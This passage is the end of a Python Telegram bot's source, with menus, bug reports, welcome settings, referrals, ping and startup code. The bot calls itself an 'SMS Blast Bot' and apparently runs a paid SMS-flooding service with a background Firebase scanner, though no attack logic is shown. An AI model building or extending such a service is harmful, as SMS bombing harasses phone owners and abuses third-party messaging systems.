        help_text(),
        reply_markup=kb([(f"{sc('back')}", _back_target(msg.from_user.id, load()))]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "cmd_help")
async def cmd_help_cb(cq: CallbackQuery, state: FSMContext):
    d = load()
    try:
        await cq.message.edit_text(
            help_text(),
            reply_markup=kb([(f"{sc('back')}", _back_target(cq.from_user.id, d))]),
            parse_mode="HTML"
        )
    except TelegramBadRequest:
        pass
    await cq.answer()

@R.callback_query(F.data == "A_AWAIT_BUG")
async def bug_report_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    await state.set_state(S.report_bug)
    await cq.message.edit_text(
        f"{em(EMOJI_WARNING, '🐞')} <b>{sc('report a bug')}</b>\n\n"
        f"ᴀᴘɴᴀ ɪssᴜᴇ ᴅᴇᴛᴀɪʟ ᴍᴇɪɴ ʟɪᴋʜᴏ (ᴛᴇxᴛ/sᴄʀᴇᴇɴsʜᴏᴛ ᴋᴀ ᴄᴀᴘᴛɪᴏɴ):",
        reply_markup=kb([(f"{sc('cancel')}", _back_target(cq.from_user.id, d))]),
        parse_mode="HTML"
    )
    await cq.answer()

@R.message(Command("bugreport"))
async def cmd_bugreport(msg: Message, state: FSMContext):
    """3-dot menu /bugreport -> same S.report_bug state (koi naya flow nahi)."""
    d = load()
    await state.set_state(S.report_bug)
    await msg.answer(
        f"╭━━━ ✦ {sc('report a bug')} ✦ ━━━╮\n\n"
        f"{em(EMOJI_WARNING, '🐞')} <b>{sc('apna bug likho')}</b>\n\n"
        f"ᴛᴇxᴛ ʏᴀ sᴄʀᴇᴇɴsʜᴏᴛ (ᴄᴀᴘᴛɪᴏɴ) ᴋᴇ sᴀᴀᴛʜ ʙʜᴇᴊᴏ.\n"
        f"ʏᴀʜ sᴇᴇᴅʜᴀ ᴏᴡɴᴇʀ ᴛᴀᴋ ᴘᴀʜᴜɴᴄʜᴇɢᴀ.\n\n"
        f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
        reply_markup=kb([(f"{sc('cancel')}", _back_target(msg.from_user.id, d))]),
        parse_mode="HTML"
    )

@R.message(S.report_bug)
async def bug_report_done(msg: Message, state: FSMContext):
    await state.clear()
    d = load()
    uid = msg.from_user.id
    name = msg.from_user.full_name or "User"
    username = f"@{msg.from_user.username}" if msg.from_user.username else "No Username"
    report_text = msg.text or msg.caption or "(no text)"

    log_text = (
        f"{em(EMOJI_WARNING, '🐞')} <b>BUG REPORT</b>\n\n"
        f"👤 <b>Name:</b> {name}\n"
        f"🆔 <b>User ID:</b> <code>{uid}</code>\n"
        f"🌐 <b>Username:</b> {username}\n"
        f"📅 <b>Time:</b> <code>{fmt_time(int(time.time()))}</code>\n\n"
        f"📝 <b>Report:</b>\n{esc(report_text)}"
    )
    # Bug report OWNER_ID ko (owner na ho to LOG_CHANNEL), sender details ke saath
    targets = []
    if OWNER_ID:
        targets.append(OWNER_ID)
    if LOG_CHANNEL_ID and LOG_CHANNEL_ID not in targets:
        targets.append(LOG_CHANNEL_ID)
    for target in targets:
        try:
            if msg.photo:
                await msg.bot.send_photo(target, msg.photo[-1].file_id, caption=log_text, parse_mode="HTML")
            elif msg.document:
                await msg.bot.send_document(target, msg.document.file_id, caption=log_text, parse_mode="HTML")
            else:
                await msg.bot.send_message(target, log_text, parse_mode="HTML")
        except Exception as e:
            log.error(f"Bug report forward failed ({target}): {e}")

    log_activity(d, "bug_report", uid, report_text[:100])
    save(d)

    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>{sc('bug reported')}</b>\n\n"
        f"ᴀᴀᴘᴋᴀ ɪssᴜᴇ ᴏᴡɴᴇʀ ᴛᴀᴋ ᴘʜᴏɴᴄʜ ɢᴀʏᴀ. Dᴇᴋʜᴇɪɴɢᴇ ᴊᴀʟᴅ! 🙏",
        reply_markup=kb([(f"{sc('back')}", _back_target(uid, d))]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:welcome:menu")
async def owner_welcome_menu(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    wel = d.get("welcome", {})
    status = f"{em(EMOJI_CHECK, '🟢')} ON" if wel.get("enabled", True) else f"{em(EMOJI_CROSS, '🔴')} OFF"
    has_custom = f"{em(EMOJI_CHECK, '✅')} sᴇᴛ" if wel.get("text") or wel.get("media") else f"{em(EMOJI_WARNING, '⚠️')} ᴅᴇғᴀᴜʟᴛ (ʀᴀɴᴅᴏᴍ ᴠɪᴅᴇᴏ)"
    text = (
        f"{em(EMOJI_GIFT, '🎉')} <b>Welcome Message Settings</b>\n\n"
        f"Status: {status}\n"
        f"Custom Msg: {has_custom}\n\n"
        f"<i>Yeh message naye users ko /start par milega.</i>"
    )
    rows = [
        [btn("ᴇᴅɪᴛ ᴛᴇxᴛ", "owner:welcome:text", EMOJI_GEAR, "✏️"), btn("sᴇᴛ ᴍᴇᴅɪᴀ", "owner:welcome:media", EMOJI_FIRE, "🖼")],
        [btn("ᴄʟᴇᴀʀ", "owner:welcome:clear", EMOJI_CROSS, "🗑"), btn("ᴘʀᴇᴠɪᴇᴡ", "owner:welcome:preview", EMOJI_STAR, "👁")],
        [cbtn(
            font_bold_smallcaps(f"🔴 {premium('disable')}" if wel.get("enabled", True) else f"🟢 {premium('enable')}"),
            "owner:welcome:toggle",
            color="danger" if wel.get("enabled", True) else "success"
        )],
        [btn("ʙᴀᴄᴋ", "owner:home", EMOJI_GEAR, "🔙")]
    ]
    await cq.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=rows), parse_mode="HTML")

@R.callback_query(F.data == "owner:welcome:toggle")
async def owner_welcome_toggle(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    wel = d.setdefault("welcome", {})
    wel["enabled"] = not wel.get("enabled", True)
    save(d)
    await cq.answer("✅ Updated!")
    await owner_welcome_menu(cq, state)

@R.callback_query(F.data == "owner:welcome:text")
async def owner_welcome_text_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.welcome_text)
    await cq.message.edit_text(
        f"{em(EMOJI_GEAR, '✏️')} <b>{sc('edit welcome message')}</b>\n\n"
        f"Naya welcome text bhejo (HTML allowed):",
        reply_markup=kb([(f"{sc('cancel')}", "owner:welcome:menu")]),
        parse_mode="HTML"
    )

@R.message(S.welcome_text)
async def owner_welcome_text_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    d.setdefault("welcome", {})["text"] = msg.text
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Welcome text updated!</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:welcome:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:welcome:media")
async def owner_welcome_media_start(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    await state.set_state(S.welcome_media)
    await cq.message.edit_text(
        f"{em(EMOJI_FIRE, '🖼')} <b>{sc('set welcome media')}</b>\n\n"
        f"Photo/Video/GIF bhejo jo welcome message ke sath dikhega:",
        reply_markup=kb([(f"{sc('cancel')}", "owner:welcome:menu")]),
        parse_mode="HTML"
    )

@R.message(S.welcome_media)
async def owner_welcome_media_done(msg: Message, state: FSMContext):
    d = load()
    if not is_owner(msg.from_user.id, d):
        await state.clear()
        return
    file_id, media_type = None, None
    if msg.photo:
        file_id, media_type = msg.photo[-1].file_id, "photo"
    elif msg.video:
        file_id, media_type = msg.video.file_id, "video"
    elif msg.animation:
        file_id, media_type = msg.animation.file_id, "animation"
    if not file_id:
        await msg.answer(f"{em(EMOJI_CROSS, '❌')} Valid photo/video/gif bhejo.", parse_mode="HTML")
        return
    d.setdefault("welcome", {})["media"] = file_id
    d["welcome"]["media_type"] = media_type
    save(d)
    await state.clear()
    await msg.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>Welcome media updated!</b>",
        reply_markup=kb([(f"{sc('back')}", "owner:welcome:menu")]),
        parse_mode="HTML"
    )

@R.callback_query(F.data == "owner:welcome:clear")
async def owner_welcome_clear(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    d.setdefault("welcome", {})["text"] = None
    d["welcome"]["media"] = None
    d["welcome"]["media_type"] = None
    save(d)
    await cq.answer("✅ Cleared! Default welcome (random video) restore ho gaya.", show_alert=True)
    await owner_welcome_menu(cq, state)

@R.callback_query(F.data == "owner:welcome:preview")
async def owner_welcome_preview(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    try:
        await send_welcome(cq.bot, cq.message.chat.id, d)
    except Exception as e:
        await cq.answer(f"❌ Preview failed: {str(e)[:50]}", show_alert=True)
        return
    await cq.answer()

@R.message(Command("stop"))
async def cmd_stop(msg: Message, state: FSMContext):
    """3-dot menu /stop -> chal rahi SMS blast ruk jaaye (existing stop logic)."""
    uid = msg.from_user.id
    async with SESSIONS_LOCK:
        session = USER_SESSIONS.get(uid)
        if not session or (session.task and session.task.done()):
            await msg.answer(
                f"{em(EMOJI_CHECK, '✅')} <b>{sc('no active sending')}</b>\n\n"
                f"ᴀʙʜɪ ᴋᴏɪ sᴇɴᴅɪɴɢ ɴᴀʜɪ ᴄʜᴀʟ ʀᴀʜɪ.",
                parse_mode="HTML"
            )
            return
        session.cancelled = True

    try:
        async with session.lock:
            current_sent = session.sent
            current_failed = session.failed
    except Exception:
        current_sent, current_failed = 0, 0

    await msg.answer(
        f"{em(EMOJI_CROSS, '🛑')} <b>{sc('stopping')}...</b>\n\n"
        f"{em(EMOJI_CHECK, '✅')} Sent: <b>{current_sent}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} Failed: <b>{current_failed}</b>\n\n"
        f"<i>ᴄᴜʀʀᴇɴᴛ sᴇɴᴅɪɴɢ ᴘᴜʀᴀ ʜᴏɴᴇ ᴋᴇ ʙᴀᴀᴅ ʀᴜᴋ ᴊᴀʏᴇɢᴀ.</i>",
        parse_mode="HTML"
    )

@R.message(Command("refer"))
async def cmd_refer(msg: Message, state: FSMContext):
    """3-dot menu /refer -> existing refer system ka premium card."""
    d = load()
    uid = msg.from_user.id
    code = generate_user_refer_code(uid, d)
    save(d)
    ref_credits = d.get("settings", {}).get("ref_credits", 3)
    me = await msg.bot.get_me()
    link = f"https://t.me/{me.username}?start={code}"
    await msg.answer(
        f"╭━━━ ✦ {sc('refer & earn')} ✦ ━━━╮\n\n"
        f"{em(EMOJI_STAR, '👥')} <b>{sc('your code')}:</b> <code>{code}</code>\n"
        f"{em(EMOJI_MONEY, '💰')} <b>{sc('per referral')}:</b> {ref_credits} {sc('credits')}\n\n"
        f"{em(EMOJI_GEAR, '🔗')} <b>{sc('share link')}:</b>\n"
        f"<code>{link}</code>\n\n"
        f"╰━━━ ✦ {sc('meena network')} ✦ ━━━╯",
        reply_markup=kb([(f"{sc('back')}", "user:home")]),
        parse_mode="HTML"
    )

@R.message(Command("ping"))
async def cmd_ping(msg: Message, state: FSMContext):
    start = time.time()
    sent = await msg.answer(f"{em(EMOJI_ROCKET, '📶')} Pinging...")
    latency_ms = int((time.time() - start) * 1000)
    d = load()
    try:
        await sent.edit_text(
            f"{em(EMOJI_CHECK, '✅')} <b>{sc('pong!')}</b>\n\n"
            f"{em(EMOJI_ROCKET, '📶')} Latency: <b>{latency_ms}ms</b>\n"
            f"{em(EMOJI_GEAR, '⚙️')} Version: <b>{_VERSION}</b>\n"
            f"{em(EMOJI_STAR, '📊')} Scanner: {get_scan_status()}",
            parse_mode="HTML"
        )
    except TelegramBadRequest:
        pass

@R.callback_query(F.data == "owner:ping")
async def owner_ping_cb(cq: CallbackQuery, state: FSMContext):
    d = load()
    if not is_owner(cq.from_user.id, d):
        await cq.answer("🚫 Owner Only!", show_alert=True)
        return
    start = time.time()
    await cq.answer("Pinging...")
    latency_ms = int((time.time() - start) * 1000) + 1
    sent = await cq.message.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>{sc('pong!')}</b>\n\n"
        f"{em(EMOJI_ROCKET, '📶')} Latency: <b>{latency_ms}ms</b>\n"
        f"{em(EMOJI_GEAR, '⚙️')} Version: <b>{_VERSION}</b>\n"
        f"{em(EMOJI_STAR, '📊')} Scanner: {get_scan_status()}\n"
        f"{em(EMOJI_ROCKET, '🚀')} Active sends: <b>{len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])}</b>",
        parse_mode="HTML"
    )
    schedule_auto_delete(cq.bot, sent.chat.id, sent.message_id, delay=3.0)

@R.callback_query(F.data == "user:ping")
async def user_ping_cb(cq: CallbackQuery, state: FSMContext):
    start = time.time()
    await cq.answer("Pinging...")
    latency_ms = int((time.time() - start) * 1000) + 1
    sent = await cq.message.answer(
        f"{em(EMOJI_CHECK, '✅')} <b>{sc('pong!')}</b>\n\n"
        f"{em(EMOJI_ROCKET, '📶')} Latency: <b>{latency_ms}ms</b>\n"
        f"{em(EMOJI_GEAR, '⚙️')} Version: <b>{_VERSION}</b>\n"
        f"{em(EMOJI_STAR, '📊')} Scanner: {get_scan_status()}",
        parse_mode="HTML"
    )
    schedule_auto_delete(cq.bot, sent.chat.id, sent.message_id, delay=3.0)

@R.callback_query(F.data == "noop")
async def noop(cq: CallbackQuery):
    await cq.answer()

# ================================================================
# ☰ 3-DOT MENU (setMyCommands) — SIRF 6 user commands
#    Command names ASCII, description premium small-caps.
#    Inline buttons nahi — user type karke / menu se use kare.
# ================================================================
USER_COMMANDS = [
    BotCommand(command="start",     description="🚀 Sᴛᴀʀᴛ Bᴏᴛ"),
    BotCommand(command="stop",      description="⛔ Sᴛᴏᴘ Bᴏᴛ"),
    BotCommand(command="ping",      description="⚡ Cʜᴇᴄᴋ Pɪɴɢ"),
    BotCommand(command="refer",     description="🔗 Rᴇꜰᴇʀ & Eᴀʀɴ"),
    BotCommand(command="help",      description="💡 Hᴇʟᴘ"),
    BotCommand(command="bugreport", description="🐞 Rᴇᴘᴏʀᴛ ᴀ Bᴜɢ"),
]


async def setup_bot_commands(bot):
    """Bot start hone par EK BAAR — 3-dot menu register."""
    try:
        await bot.set_my_commands(USER_COMMANDS, scope=BotCommandScopeAllPrivateChats())
        log.info(f"☰ 3-dot menu set: {len(USER_COMMANDS)} user commands")
    except Exception as e:
        log.error(f"set_my_commands failed: {e}")

async def main():
    bot = Bot(token=BOT_TOKEN)
    # 🎨 small-caps + button colours — har outgoing message ek hi jagah se style hota hai
    install_style_engine(bot)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(R)
    me = await bot.get_me()
    log.info(f"@{me.username} — SMS Blast Bot {_VERSION} started!")
    # ☰ 3-dot menu: EK BAAR yahin register (dp.start_polling se pehle)
    await setup_bot_commands(bot)
    # NOTE (ADDED): shared HTTP pool yahin warm-up ho jaata hai, taaki pehla
    # bulk add / scan bhi bina kisi extra latency ke turant tez chale.
    try:
        await get_http_session()
    except Exception as e:
        log.warning(f"HTTP session warm-up failed: {e}")

    scanner_task = asyncio.create_task(background_firebase_scanner(bot))
    log.info("Background scanner task created")

    try:
        await bot.send_message(
            MAIN_OWNER,
            f"{em(EMOJI_ROCKET, '🚀')} <b>SMS Blast Bot {_VERSION} Online!</b>\n@{me.username}\n"
            f"<code>{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</code>\n\n"
            f"{em(EMOJI_GEAR, '🔄')} <b>Background Scanner:</b> Starting...\n"
            f"{em(EMOJI_WARNING, '⏱')} Auto-Scan Interval: <b>1 minute</b>\n"
            f"{em(EMOJI_STAR, '👥')} <b>Per-User Sessions:</b> ENABLED\n"
            f"{em(EMOJI_ROCKET, '🚀')} <b>Concurrent Users:</b> 1000+\n"
            f"{em(EMOJI_LOCK, '🔒')} <b>Number Protection:</b> ENABLED\n"
            f"{em(EMOJI_VIDEO, '📹')} <b>Video Section & Auto-Send:</b> ENABLED\n"
            f"{em(EMOJI_MONEY, '💸')} <b>Credit Transfer:</b> ENABLED\n"
            f"{em(EMOJI_MONEY, '💰')} <b>Deduct Credits All:</b> ENABLED (No Notifications)\n"
            f"👤 <b>Bot Owner:</b> {SUPER_ADMIN_NAME}",
            parse_mode="HTML"
        )
    except Exception as e:
        log.warning(f"Owner notify: {e}")

    try:
        await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())
    finally:
        # NOTE (ADDED): clean shutdown — scanner task cancel, shared HTTP pool
        # aur bot session band. Pehle ye cleanup nahi hota tha, jisse restart
        # par "Unclosed client session" warnings aate the.
        scanner_task.cancel()
        try:
            await scanner_task
        except (asyncio.CancelledError, Exception):
            pass
        try:
            await close_http_session()
        except Exception as e:
            log.warning(f"HTTP session close failed: {e}")
        try:
            await bot.session.close()
        except Exception:
            pass
        log.info("Bot shutdown complete")

def run_bot():
    """Styler kabhi bhi bot start hone se na roke — exception par bina style chalao."""
    try:
        asyncio.run(main())
    except Exception as e:
        log.exception(f"main() failed: {e}")
        raise

if __name__ == "__main__":
    try:
        run_bot()
    except Exception as e:
        # Bot crash na ho — user ko saaf message mile
        log.error(f"🚨 Bot start nahi ho paaya: {e}")
        print(f"\n🚨 Bot start nahi ho paaya: {e}\n")
        raise SystemExit(1)
